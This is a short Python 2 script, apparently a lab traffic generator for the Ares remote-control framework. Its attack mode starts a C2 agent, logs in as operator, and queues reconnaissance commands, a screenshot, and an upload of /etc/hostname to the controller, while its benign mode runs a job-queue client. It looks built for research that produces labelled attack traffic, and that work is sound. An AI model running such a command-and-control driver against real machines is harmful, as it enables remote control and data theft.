#!/usr/bin/env python2
"""Ares 2017 lab generator. attack: real agent + operator queuing commands on the real Flask C2. benign: job-queue client."""
import os, sys, time, subprocess, getpass, uuid, requests
MODE = os.environ.get("MODE", "attack")
time.sleep(2)
if MODE == "benign":
    execfile("/lab/benign_client.py"); sys.exit(0)
if MODE != "attack":
    sys.exit("unknown mode " + MODE)
B = "http://victim:8080"
for i in range(30):
    try:
        requests.get(B + "/login", timeout=2); break
    except Exception:
        time.sleep(1)
agent = subprocess.Popen([sys.executable, "/lab/run_agent.py"])
op = requests.Session()
op.post(B + "/login", data={"password": "lab-only-pass"})      # first visit defines the admin password
op.post(B + "/login", data={"password": "lab-only-pass"}, allow_redirects=False)
agent_id = getpass.getuser() + "_" + str(uuid.getnode())      # same rule as Agent.get_UID()
time.sleep(4)
for cmd in ["whoami", "uname -a", "screenshot", "upload /etc/hostname"]:
    r = op.post(B + "/api/" + agent_id + "/push", data={"cmdline": cmd})
    print("push", cmd, r.status_code)
    time.sleep(3)
time.sleep(3)
agent.terminate()
print("attack done")
